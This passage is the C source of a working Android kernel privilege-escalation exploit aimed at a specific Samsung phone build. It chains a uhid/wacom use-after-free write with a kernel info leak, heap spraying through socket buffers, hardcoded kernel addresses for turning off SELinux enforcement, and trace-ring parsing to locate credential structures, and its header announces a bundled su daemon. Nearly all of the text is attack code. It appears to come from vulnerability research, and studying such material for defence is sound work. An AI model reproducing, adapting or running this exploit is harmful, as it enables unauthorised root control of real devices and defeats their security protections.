/*
 * SPDX-License-Identifier: GPL-2.0-only
 * Session 15 — functional su daemon/client for the SM-G990U3 5.4 chain.
 * Derived from CVE-2026-99491 research (Copyright (C) 2026 woshigenm,
 * GPL-2.0-only), adapted for Linux 5.4.289-qgki (G990U3UESOIZK2).
 */
/*
 * CVE-2026-99491 - 5.4 adaptation: minimal --selinux-only write test.
 * Derived from CVE-2026-99491/src/exp.c (GPL-2.0-only); includes Session 15
 * integrated su daemon (--su-daemon) forked in-process from the root child.
 * Only the wacom UAF write primitive + the CVE-2026-98499 leak are used.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <sys/ptrace.h>
#include <linux/ptrace.h>
#include <linux/input.h>
#include <sys/syscall.h>
#include <linux/uhid.h>
#include <poll.h>
#include <sched.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <arpa/inet.h>
#include <sys/un.h>
#include <sys/prctl.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef TIOCSCTTY
#define TIOCSCTTY 0x540E
#endif

#define UHID_BUS_USB      0x03
#define WACOM_VID         0x056a
#define PHYS_COMMON       "uhidpair/99"
#define NAME_TOUCH        "wacom-pair-touch"
#define NAME_PAD          "wacom-pair-pad"
#define NAME_ANCHOR       "wacom-anchor"
#define MAXEV             256

/* --- 5.4 link-time constants (G990U3UESOIZK2) ----------------------- */
#define LINKED_WORKER_CFI  0xffffffc0117c3c94ULL /* uhid_device_add_worker.cfi_jt */
#define SELINUX_STATE_LINK 0xffffffc013290000ULL
#define SELINUX_ENF_OFF    0x1                   /* hipotesis a validar */
#define SELINUX_ENF_LINK   0xffffffc013449414ULL /* avc_denied usa esta global */
#define IDX_TEXT_LO        2284
#define IDX_TEXT_HI        2285
#define UHID_WAITQ_SELF    0x1168ULL

/* --- input_dev offsets, 5.4 disasm ---------------------------------- */
#define DEV_EVBIT        40
#define DEV_SWBIT        200
#define DEV_SW           464
#define DEV_EVENT        496
#define DEV_GRAB         504
#define DEV_EVENT_LOCK   512
#define DEV_NUM_VALS     1512   /* 0x5e8 (was 1520 in 5.15) */
#define DEV_MAX_VALS     1516   /* 0x5ec (was 1524 in 5.15) */
#define DEV_VALS         1520   /* 0x5f0 (was 1528 in 5.15) */

#define SPRAY_LEN  1664UL
#define SPRAY_PAIRS 24
#define EXPECT_VALUE ((14u << 16) | 5u)

/* Session 6-bis: zero-write residue marker.  The EV_SYN path in
 * input_handle_event() executes "str xzr,[dev,#0x608]" after the store, so
 * pre-filling the fake input_dev's +0x608 with this marker leaves proof in
 * the reclaiming skb that the UAF write actually landed. */
#define DEV_SYN_RESIDUE 0x608UL
#define ZERO_MARKER     0x4141414141414141ULL

#ifndef AT_EMPTY_PATH
#define AT_EMPTY_PATH 0x1000
#endif
#ifndef __NR_execveat
#define __NR_execveat 281
#endif

/* Two-lease execve flow (Session 6-bis): target dynamic binary + copied
 * linker whose PT_INTERP is patched to a path we control (same length). */
#define TGT_BIN   "/data/local/tmp/poc_tgt"
#define TGT_LD    "/data/local/tmp/ld64"
#define SYS_LD    "/system/bin/linker64"
#define NEW_INTERP "/data/local/tmp/ld64"
#define ORIG_INTERP "/system/bin/linker64"

struct anchor {
    int fd;
    int evfd;
    unsigned char rdesc[64];
    size_t rlen;
    char node[32];
};

static int spray_fd[SPRAY_PAIRS][2];

static const unsigned char rdesc_touch[] = {
    0x05, 0x0d, 0x09, 0x04, 0xa1, 0x01, 0x85, 0x01,
    0x05, 0x0d, 0x09, 0x22, 0xa1, 0x00,
    0x09, 0x42, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x05, 0x01, 0x09, 0x30,
    0x16, 0x01, 0x00, 0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x31, 0x26, 0xff, 0x7f, 0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0xc0,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0
};

static const unsigned char rdesc_pad[] = {
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x01, 0x85, 0x02,
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x02,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x86, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x06, 0x0d, 0xff, 0x0a, 0x54, 0x04,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0, 0xc0
};

static long now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000LL + ts.tv_nsec / 1000000;
}

static int uhid_open(void) {
    int fd = open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
    if (fd < 0) perror("open /dev/uhid");
    return fd;
}

static int uhid_create(int fd, const char *name, const char *phys,
                       unsigned pid, const unsigned char *rdesc, size_t rlen) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    strncpy((char *)ev.u.create2.name, name, sizeof(ev.u.create2.name) - 1);
    if (phys)
        strncpy((char *)ev.u.create2.phys, phys, sizeof(ev.u.create2.phys) - 1);
    strncpy((char *)ev.u.create2.uniq, name, sizeof(ev.u.create2.uniq) - 1);
    memcpy(ev.u.create2.rd_data, rdesc, rlen);
    ev.u.create2.rd_size = rlen;
    ev.u.create2.bus = BUS_USB;
    ev.u.create2.vendor = WACOM_VID;
    ev.u.create2.product = pid;
    if (write(fd, &ev, sizeof(ev)) < 0) {
        perror("UHID_CREATE2");
        return -1;
    }
    return 0;
}

static int uhid_destroy(int fd) {
    struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_DESTROY;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int uhid_input2(int fd, const unsigned char *payload, int inrange) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = 6;
    if (payload)
        memcpy(ev.u.input2.data, payload, sizeof(ev.u.input2.data));
    ev.u.input2.data[0] = 0x01;           /* report id 1 */
    ev.u.input2.data[1] = inrange ? 1 : 0;/* InRange */
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int uhid_input_raw(int fd, const unsigned char *data, size_t n) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = n;
    memcpy(ev.u.input2.data, data, n);
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int pump_until_start(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            usleep(5000);
            continue;
        }
        if (n <= 0)
            continue;
        if (ev.type == UHID_START)
            return 1;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return 0;
}

static int pump_drain(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    int idle = 0;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            if (++idle >= 2)
                return 0;
            usleep(10000);
            continue;
        }
        idle = 0;
        if (n <= 0)
            continue;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return -1;
}

static size_t gen_rdesc(unsigned index, unsigned char *out) {
    static const unsigned char tpl[] = {
        0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01,
        0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,
        0x85, 0x01,
        0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01,
        0x75, 0x08, 0x95, 0x01, 0x81, 0x02,
        0x05, 0x0d, 0x1a, 0x00, 0x01,
        0x2a, 0x00, 0x00,           /* Usage Maximum (patched) */
        0x09, 0x5b,
        0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f,
        0x75, 0x20, 0x95, 0x01, 0x81, 0x02,
        0xc0, 0xc0
    };
    unsigned usage_max = 0x0100 + index - 1;
    memcpy(out, tpl, sizeof(tpl));
    for (size_t i = 0; i + 2 < sizeof(tpl); i++) {
        if (out[i] == 0x2a && out[i + 3] == 0x09 && out[i + 4] == 0x5b) {
            out[i + 1] = usage_max & 0xff;
            out[i + 2] = usage_max >> 8;
            break;
        }
    }
    return sizeof(tpl);
}

static int list_events(char names[MAXEV][16]) {
    DIR *d = opendir("/dev/input");
    int n = 0;
    struct dirent *e;
    if (!d)
        return 0;
    while ((e = readdir(d)) && n < MAXEV) {
        if (strncmp(e->d_name, "event", 5) == 0)
            snprintf(names[n++], 16, "%s", e->d_name);
    }
    closedir(d);
    return n;
}

static int find_new_event(char old[MAXEV][16], int nold, char *out, size_t outsz,
                          long timeout_ms) {
    long dl = now_ms() + timeout_ms;
    while (now_ms() < dl) {
        char cur[MAXEV][16];
        int n = list_events(cur);
        for (int i = 0; i < n; i++) {
            int seen = 0;
            for (int j = 0; j < nold; j++)
                if (!strcmp(cur[i], old[j])) { seen = 1; break; }
            if (!seen) {
                snprintf(out, outsz, "/dev/input/%s", cur[i]);
                return 0;
            }
        }
        usleep(10000);
    }
    return -1;
}

static int read_msc_serial(int evfd, unsigned *val, long timeout_ms) {
    long dl = now_ms() + timeout_ms;
    struct input_event ev;
    while (now_ms() < dl) {
        ssize_t n = read(evfd, &ev, sizeof(ev));
        if (n == (ssize_t)sizeof(ev)) {
            if (ev.type == EV_MSC && ev.code == MSC_SERIAL) {
                *val = (unsigned)ev.value;
                return 0;
            }
            continue;
        }
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
            usleep(5000);
        else
            usleep(5000);
    }
    return -1;
}

static int leak_read(int uhidfd, int evfd, const unsigned char *payload,
                     int inrange, unsigned *val) {
    struct input_event ev;
    while (read(evfd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
        ;
    if (uhid_input2(uhidfd, payload, inrange) < 0)
        return -1;
    return read_msc_serial(evfd, val, 500);
}

static int spray_setup(void) {
    int rcv = 1048576;
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        spray_fd[p][0] = spray_fd[p][1] = -1;
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray_fd[p]) < 0) {
            perror("socketpair");
            return -1;
        }
        for (int e = 0; e < 2; e++) {
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
        }
    }
    return 0;
}

static int spray_fire(long n, const unsigned char *buf) {
    cpu_set_t saved, one;
    if (sched_getaffinity(0, sizeof(saved), &saved) < 0)
        return -1;
    long per_cpu = n / 8;
    for (int c = 0; c < 8; c++) {
        if (!CPU_ISSET(c, &saved))
            continue;
        CPU_ZERO(&one);
        CPU_SET(c, &one);
        sched_setaffinity(0, sizeof(one), &one);
        for (long i = 0; i < per_cpu; i++) {
            int p = (int)(i % SPRAY_PAIRS);
            if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN) {
                perror("spray write");
                sched_setaffinity(0, sizeof(saved), &saved);
                return -1;
            }
        }
    }
    sched_setaffinity(0, sizeof(saved), &saved);
    return 0;
}

static int spray_spread(long n, long ms, const unsigned char *buf) {
    const long chunk = 384;
    long chunks = (n + chunk - 1) / chunk;
    long gap_us = chunks > 1 ? ms * 1000 / (chunks - 1) : 0;
    if (gap_us < 1000)
        gap_us = 1000;
    for (long c = 0; c < chunks; c++) {
        long k = (c == chunks - 1) ? n - chunk * (chunks - 1) : chunk;
        if (k > 0 && spray_fire(k, buf) < 0)
            return -1;
        if (c < chunks - 1)
            usleep(gap_us);
    }
    return 0;
}

static void spray_release(void) {
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][0] >= 0) {
            close(spray_fd[p][0]);
            close(spray_fd[p][1]);
            spray_fd[p][0] = spray_fd[p][1] = -1;
        }
    }
}

static void spray_drain(void) {
    static unsigned char tmp[65536];
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][1] < 0)
            continue;
        for (;;) {
            ssize_t n = recv(spray_fd[p][1], tmp, sizeof(tmp), MSG_DONTWAIT);
            if (n <= 0)
                break;
        }
    }
}

/* Session 6-bis diagnostic: drain the sprayed skbs and look for residue
 * written by input_handle_event() into the reclaiming fake input_dev.
 * The fixed-word path flips sw[] at +0x1d0 from 1<<14 to 0 and leaves
 * num_vals at +0x5e8 = 1.  Counts how many payloads show that residue. */
static int g_reclaim_sw, g_reclaim_nv, g_reclaim_syn, g_reclaim_chunks;

static void spray_drain_check(void) {
    g_reclaim_sw = g_reclaim_nv = g_reclaim_syn = g_reclaim_chunks = 0;
    unsigned char *buf = malloc(1UL << 20);
    if (!buf) { spray_drain(); return; }
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][1] < 0)
            continue;
        size_t used = 0;
        for (;;) {
            if (used + SPRAY_LEN > (1UL << 20))
                used = 0;
            ssize_t n = recv(spray_fd[p][1], buf + used,
                             (1UL << 20) - used, MSG_DONTWAIT);
            if (n <= 0)
                break;
            used += (size_t)n;
            while (used >= SPRAY_LEN) {
                uint32_t nv;
                uint64_t sw, ev, mk;
                memcpy(&nv, buf + DEV_NUM_VALS, 4);
                memcpy(&sw, buf + 0x1d0, 8);
                memcpy(&ev, buf + DEV_EVBIT, 8);
                memcpy(&mk, buf + DEV_SYN_RESIDUE, 8);
                g_reclaim_chunks++;
                if (nv != 0)
                    g_reclaim_nv++;
                if (ev & 1ULL) {
                    /* EV_SYN payload: kernel zeroed the +0x608 residue. */
                    if (mk != ZERO_MARKER)
                        g_reclaim_syn++;
                } else if (sw != (1ULL << 14)) {
                    /* fixed-word payload: kernel flipped sw bit 14 to 0. */
                    g_reclaim_sw++;
                }
                memmove(buf, buf + SPRAY_LEN, used - SPRAY_LEN);
                used -= SPRAY_LEN;
            }
        }
    }
    free(buf);
}

static int anchor_create(struct anchor *a, unsigned index) {
    char old[MAXEV][16];
    int nold = list_events(old);
    a->rlen = gen_rdesc(index, a->rdesc);
    a->fd = uhid_open();
    if (a->fd < 0)
        return -1;
    if (uhid_create(a->fd, NAME_ANCHOR, NULL, 0x2200 + index, a->rdesc,
                    a->rlen) < 0)
        return -1;
    /* hid-wacom probe + input registration runs asynchronously and can
     * take longer than a second under load. */
    if (find_new_event(old, nold, a->node, sizeof(a->node), 9000) < 0) {
        fprintf(stderr, "[-] no evdev node for anchor index %u\n", index);
        return -1;
    }
    a->evfd = open(a->node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (a->evfd < 0) {
        perror("open evdev");
        return -1;
    }
    if (!pump_until_start(a->fd, now_ms() + 9000)) {
        fprintf(stderr, "[-] probe did not start (index %u)\n", index);
        return -1;
    }
    pump_drain(a->fd, now_ms() + 1000);
    return 0;
}

static void anchor_close(struct anchor *a) {
    if (a->evfd >= 0)
        close(a->evfd);
    if (a->fd >= 0) {
        uhid_destroy(a->fd);
        close(a->fd);
    }
    a->fd = a->evfd = -1;
}

static int leak_word(unsigned index, unsigned *val) {
    struct anchor a = { .fd = -1, .evfd = -1 };
    if (anchor_create(&a, index) < 0) {
        anchor_close(&a);
        return -1;
    }
    int rc = leak_read(a.fd, a.evfd, NULL, 1, val);
    anchor_close(&a);
    return rc;
}

static void build_direct_uaf(unsigned char *buf, size_t len,
                             unsigned long long vals_target, int syn_zero) {
    /* input_event() gates on dev->evbit: the SYN zero store needs EV_SYN
     * (bit0) to be accepted, while the switch-word path stays exactly as
     * before (no SYN store). */
    unsigned long long evbit = syn_zero ? 0x21ULL : 0x20ULL;
    unsigned long long swbit = 1UL << 14;     /* SW_MUTE_DEVICE */
    unsigned long long sw_state = 1UL << 14;  /* state change 1 -> 0 */
    unsigned num_vals = 0;
    unsigned max_vals = 0x1000;               /* no flush */

    memset(buf, 0, len);
    memcpy(buf + DEV_EVBIT, &evbit, 8);
    memcpy(buf + DEV_SWBIT, &swbit, 8);
    /* input_dev+0x1d0 is the inline sw[] state bitmap (measured from
     * input_handle_event: EV_SW loads swbit at +0xc8 and sw at +0x1d0).
     * The TOUCHONOFF pad report carries value 0.  With the state
     * asserted the switch itself is stored (fixed word); with the state
     * left clear the switch is dropped and input_sync's EV_SYN stores
     * eight zero bytes at vals[0] instead.  event@0x1f0 and grab@0x1f8
     * stay 0. */
    if (!syn_zero)
        memcpy(buf + 0x1d0, &sw_state, 8);
    else {
        unsigned long long marker = ZERO_MARKER;
        memcpy(buf + DEV_SYN_RESIDUE, &marker, 8);
    }
    memcpy(buf + DEV_NUM_VALS, &num_vals, 4);
    memcpy(buf + DEV_MAX_VALS, &max_vals, 4);
    memcpy(buf + DEV_VALS, &vals_target, 8);
}

static int direct_uaf_write_ex(unsigned long long target, long spray_n,
                               long spread_ms, int syn_zero) {
    unsigned char *spray_buf = malloc(SPRAY_LEN);
    int fd_t = -1, fd_p = -1;
    int rc = -1;

    if (!spray_buf)
        return -1;
    fd_t = uhid_open();
    fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0)
        goto out;
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0 ||
        uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0)
        goto out;
    {
        long t0 = now_ms();

        pump_until_start(fd_t, t0 + 1500);
        pump_until_start(fd_p, t0 + 1500);
    }
    uhid_destroy(fd_t);
    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);
    spray_spread(spray_n, spread_ms, spray_buf);
    {
        unsigned char rep[2] = { 0x02, 0x02 }; /* MUTE_DEVICE=1 */

        uhid_input_raw(fd_p, rep, sizeof(rep));
    }
    usleep(150000);
    rc = 0;
out:
    if (fd_p >= 0) {
        uhid_destroy(fd_p);
        close(fd_p);
    }
    if (fd_t >= 0) {
        uhid_destroy(fd_t);
        close(fd_t);
    }
    free(spray_buf);
    return rc;
}

static int direct_uaf_write(unsigned long long target, long spray_n,
                            long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 0);
}

static int direct_uaf_write_syn(unsigned long long target, long spray_n,
                                long spread_ms) {
    return direct_uaf_write_ex(target, spray_n, spread_ms, 1);
}

/* Retry a write until the residue in the reclaiming skb proves that the
 * store really executed on the fake input_dev. */
static int write_zero_reliable(unsigned long long target, long spray_n,
                               long spread_ms, int max_tries) {
    for (int t = 0; t < max_tries; t++) {
        if (direct_uaf_write_syn(target, spray_n, spread_ms) < 0)
            continue;
        spray_drain_check();
        printf("[*] zero @ %#llx try %d: syn_reclaim=%d\n",
               target, t + 1, g_reclaim_syn);
        if (g_reclaim_syn > 0)
            return 0;
    }
    return -1;
}

static int write_fixed_reliable(unsigned long long target, long spray_n,
                                long spread_ms, int max_tries) {
    for (int t = 0; t < max_tries; t++) {
        if (direct_uaf_write(target, spray_n, spread_ms) < 0)
            continue;
        spray_drain_check();
        printf("[*] fixed @ %#llx try %d: sw=%d nv=%d\n",
               target, t + 1, g_reclaim_sw, g_reclaim_nv);
        if (g_reclaim_sw > 0 || g_reclaim_nv > 0)
            return 0;
    }
    return -1;
}



/* ==================================================================== */
/* Cred discovery through the kmem raw ring (adapted to 5.4)             */
/* ==================================================================== */
#define TR_PATH "/sys/kernel/tracing"
#define TR_PAGE 4096UL
#define CRED_REQ 0xb0ULL
#define CRED_REQ_54 0xa8ULL /* sizeof(struct cred) in this 5.4 build */
#define CRED_SITE_LINK  0xffffffc010330d74ULL /* prepare_creds after bl kmem_cache_alloc */
#define CRED_SITE_LINK2 0xffffffc010330c40ULL /* cred_alloc_blank after bl kmem_cache_alloc */
#define TRACE_BUF_BYTES (16UL << 20)
#define CHILD_HELLO 0x9941cce1U

static unsigned long long g_slide;
static unsigned long long g_cred_site_low21, g_cred_site2_low21;
static int g_tr_npts;
static unsigned long long g_tr_ptrs[16];
static int g_tr_counts[16];
static int g_tr_pidhit, g_tr_reqhit, g_tr_sitehit, g_tr_typehit;

static int trace_wr(const char *path, const char *s) {
    int fd = open(path, O_WRONLY);
    if (fd < 0) return -1;
    ssize_t n = write(fd, s, strlen(s));
    close(fd);
    return n < 0 ? -1 : 0;
}
static void trace_drain_cpu(int cpu) {
    static unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0) return;
    size_t total = 0;
    while (total < (16UL << 20)) {
        ssize_t n = read(fd, tmp, sizeof(tmp));
        if (n <= 0) break;
        total += (size_t)n;
    }
    close(fd);
}
static void trace_reset(void) {
    int fd = open(TR_PATH "/trace", O_WRONLY | O_TRUNC);
    if (fd >= 0) close(fd);
    for (int c = 0; c < 8; c++) trace_drain_cpu(c);
}
static void trace_kick(void) {
    size_t n = 4UL << 20;
    unsigned char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED) return;
    for (size_t i = 0; i < n; i += TR_PAGE) p[i] = 1;
    munmap(p, n);
}
static int trace_prepare(void) {
    /* Session 6-bis: install enable_event triggers through rss_stat/trigger;
     * direct writes to kmem_cache_alloc/enable are denied for uid=2000.
     * Only kmem_cache_alloc is needed (cred_jar uses it); the kmalloc trigger
     * is removed to keep the 1410KB/CPU ring from overflowing during exec. */
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger", "!enable_event:kmem:kmem_cache_alloc\n");
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger", "!enable_event:kmem:kmalloc\n");
    if (trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
                 "enable_event:kmem:kmem_cache_alloc\n") != 0) return -1;
    /* Do NOT reset/truncate the ring after this point: trace_reset() before
     * every exec was discarding the cred allocation we need to parse. */
    trace_kick();
    usleep(30000);
    return 0;
}
static unsigned trace_u16(const unsigned char *b, size_t o) {
    unsigned v; memcpy(&v, b + o, 2); return v & 0xffff;
}
static unsigned trace_u32(const unsigned char *b, size_t o) {
    unsigned v; memcpy(&v, b + o, 4); return v;
}
static unsigned long long trace_u64(const unsigned char *b, size_t o) {
    unsigned long long v; memcpy(&v, b + o, 8); return v;
}
static long trace_read_cpu(int cpu, unsigned char *buf, size_t cap) {
    char path[128]; size_t tot = 0;
    snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0) return -1;
    while (tot < cap) {
        struct pollfd pfd = { .fd = fd, .events = POLLIN };
        int pr = poll(&pfd, 1, 500); /* never block >500ms per read */
        if (pr <= 0) break;
        ssize_t n = read(fd, buf + tot, cap - tot);
        if (n <= 0) break;
        tot += (size_t)n;
    }
    close(fd);
    return (long)tot;
}
/* Collect cred_jar allocations belonging to `pid`.  The site is compared
 * with the *runtime* call site (link address + KASLR slide), because this
 * Samsung 5.4 build uses 4KB-granular KASLR (slide 0x58000). */
static unsigned long long trace_cred_ptr(const unsigned char *b, size_t n, int pid) {
    unsigned long long last = 0;
    g_tr_pidhit = g_tr_reqhit = g_tr_sitehit = g_tr_typehit = 0;
    g_tr_npts = 0;
    memset(g_tr_counts, 0, sizeof(g_tr_counts));
    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + TR_PAGE) end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total; int data = 0;
            if (tl == 29) { if (!td) break; total = 4 + trace_u32(b, o + 4); }
            else if (tl == 30 || tl == 31) total = 8;
            else if (tl == 0) { total = 4 + trace_u32(b, o + 4); data = 1; }
            else { total = 4 + tl * 4; data = 1; }
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 41 <= end &&
                (int)trace_u32(b, p + 4) == pid) {
                unsigned long long site = trace_u64(b, p + 8);
                unsigned long long ptr  = trace_u64(b, p + 16);
                unsigned long long req  = trace_u64(b, p + 24);
                unsigned s21 = (unsigned)(site & 0x1fffff);
                unsigned type = trace_u16(b, p);
                g_tr_pidhit++;
                if (type == 233) g_tr_typehit++;
                if (type == 233 && (req == CRED_REQ || req == CRED_REQ_54))
                    g_tr_reqhit++;
                if (type == 233 &&
                    (s21 == g_cred_site_low21 || s21 == g_cred_site2_low21)) {
                    g_tr_sitehit++;
                    if (g_tr_sitehit <= 6)
                        printf("[t] type=%u site=%#llx req=%#llx ptr=%#llx\n",
                               type, site, req, ptr);
                }
                if (type == 233 &&
                    (req == CRED_REQ || req == CRED_REQ_54) &&
                    (s21 == g_cred_site_low21 || s21 == g_cred_site2_low21)) {
                    int dup = 0;
                    for (int k = 0; k < g_tr_npts; k++)
                        if (g_tr_ptrs[k] == ptr) { dup = 1; g_tr_counts[k]++; }
                    if (!dup && g_tr_npts < 16) {
                        g_tr_counts[g_tr_npts] = 1;
                        g_tr_ptrs[g_tr_npts++] = ptr;
                    }
                    last = ptr;
                }
            }
            if (total < 4) break;
            o += total;
        }
    }
    return last;
}

/* ==================================================================== */
/* Child that reports identity and can exec id / shell                   */
/* ==================================================================== */
static int read_full(int fd, void *buf, size_t n) {
    size_t got = 0; unsigned char *p = buf;
    while (got < n) {
        ssize_t r = read(fd, p + got, n - got);
        if (r <= 0) return -1;
        got += (size_t)r;
    }
    return 0;
}
static void report_ids(void) {
    uint64_t ids[3] = { 0, 0, 0 };
    FILE *f = fopen("/proc/self/status", "r");
    ids[0] = (uint32_t)getuid();
    ids[1] = (uint32_t)geteuid();
    if (f) {
        char sb[4096]; size_t n = fread(sb, 1, sizeof(sb) - 1, f);
        fclose(f); sb[n] = 0;
        char *p = strstr(sb, "CapEff:");
        if (p) ids[2] = strtoull(p + 7, NULL, 16);
    }
    (void)!write(4, ids, sizeof(ids));
}
static void report_caps_text(void) {
    char sb[4096];
    size_t n = 0;
    FILE *f = fopen("/proc/self/status", "r");
    if (f) {
        n = fread(sb, 1, sizeof(sb) - 1, f);
        fclose(f);
    }
    sb[n] = 0;
    char out[384];
    int len = 0;
    static const char *keys[] = {
        "CapInh:", "CapPrm:", "CapEff:", "CapBnd:", "CapAmb:"
    };
    for (int i = 0; i < 5; i++) {
        char *p = strstr(sb, keys[i]);
        if (!p)
            continue;
        char *e = strchr(p, '\n');
        int k = e ? (int)(e - p) : (int)strlen(p);
        if (len + k + 2 < (int)sizeof(out)) {
            memcpy(out + len, p, (size_t)k);
            len += k;
            out[len++] = ' ';
        }
    }
    out[len++] = '\n';
    (void)!write(4, out, (size_t)len);
}
#ifndef __NR_finit_module
#define __NR_finit_module 273
#endif
#ifndef __NR_delete_module
#define __NR_delete_module 106
#endif

struct mod_op_result {
    int32_t ret;
    int32_t err;
    int32_t found;
    int32_t pad;
    int32_t del_ret;
    int32_t del_err;
    int32_t chroot_ret;
    int32_t chroot_err;
    int32_t seccomp;
    int32_t pad2;
    char mods_disabled[64];
    char cmdline[256];
    char line[256];
};

static int read_small_file(const char *path, char *buf, size_t sz) {
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    ssize_t r;
    int e;

    if (fd < 0)
        return -errno;
    errno = 0;
    r = read(fd, buf, sz - 1);
    e = errno;
    close(fd);
    if (r < 0)
        return -e;
    buf[r] = 0;
    while (r > 0 && (buf[r - 1] == '\n' || buf[r - 1] == '\r'))
        buf[--r] = 0;
    return (int)r;
}

static void child_diag(struct mod_op_result *res) {
    char sb[2048];
    char *p;
    int e = errno;

    if (read_small_file("/proc/sys/kernel/modules_disabled",
                        res->mods_disabled, sizeof(res->mods_disabled)) < 0)
        snprintf(res->mods_disabled, sizeof(res->mods_disabled), "errno=%d", errno);
    errno = e;
    if (read_small_file("/proc/cmdline", res->cmdline,
                        sizeof(res->cmdline)) < 0)
